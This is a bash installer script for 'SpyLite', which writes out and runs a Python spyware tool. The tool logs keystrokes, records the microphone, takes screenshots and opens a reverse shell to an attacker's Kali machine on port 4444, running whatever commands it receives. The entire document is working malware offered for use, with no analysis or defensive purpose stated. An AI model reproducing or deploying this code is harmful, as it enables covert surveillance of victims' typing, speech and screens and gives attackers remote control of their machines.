#!/bin/bash

# === SpyLite Installer for Linux ===
echo "[*] Starting SpyLite setup..."

# === Update & Install System Dependencies ===
sudo apt update && sudo apt install -y python3 python3-pip python3-venv portaudio19-dev libasound2-dev scrot git

# === Create Project Directory ===
mkdir -p ~/SpyLite && cd ~/SpyLite

# === Create Virtual Environment ===
python3 -m venv .venv
source .venv/bin/activate

# === Install Python Libraries ===
pip install pynput sounddevice wavio pyautogui Pillow requests

# === Create Config File ===
cat <<EOF > config.py
MIC_DURATION = 60
AUDIO_FILENAME = "mic.wav"
SCREENSHOT_FILENAME = "screen.png"
KEYLOG_FILENAME = "keys.txt"
HOST = "192.168.0.4"  # Replace with your Kali IP
PORT = 4444
EOF

# === Create SpyLite Script ===
cat <<'EOF' > spy_remote.py
import socket, subprocess, os, sounddevice as sd, wavio, pyautogui
from pynput import keyboard
import threading

from config import MIC_DURATION, AUDIO_FILENAME, SCREENSHOT_FILENAME, KEYLOG_FILENAME, HOST, PORT

def on_press(key):
    with open(KEYLOG_FILENAME, "a") as f:
        f.write(str(key) + "\n")

def start_keylogger():
    listener = keyboard.Listener(on_press=on_press)
    listener.start()

def record_audio():
    fs = 44100
    recording = sd.rec(int(MIC_DURATION * fs), samplerate=fs, channels=2)
    sd.wait()
    wavio.write(AUDIO_FILENAME, recording, fs, sampwidth=2)

def take_screenshot():
    screenshot = pyautogui.screenshot()
    screenshot.save(SCREENSHOT_FILENAME)

def reverse_shell():
    try:
        s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
        s.connect((HOST, PORT))
        s.send(os.getcwd().encode())
        while True:
            command = s.recv(1024).decode().strip()
            if command.lower() == 'exit':
                break
            elif command.startswith('cd '):
                try:
                    os.chdir(command[3:])
                    s.send(os.getcwd().encode())
                except Exception as e:
                    s.send(str(e).encode())
            else:
                output = subprocess.getoutput(command)
                s.send(output.encode())
        s.close()
    except Exception as e:
        pass

def main():
    print("SpyLite Remote started...")
    threading.Thread(target=start_keylogger).start()
    threading.Thread(target=record_audio).start()
    threading.Thread(target=take_screenshot).start()
    threading.Thread(target=reverse_shell).start()

if __name__ == "__main__":
    main()
EOF

# === Run SpyLite ===
echo "[*] Running SpyLite Remote..."
python3 spy_remote.py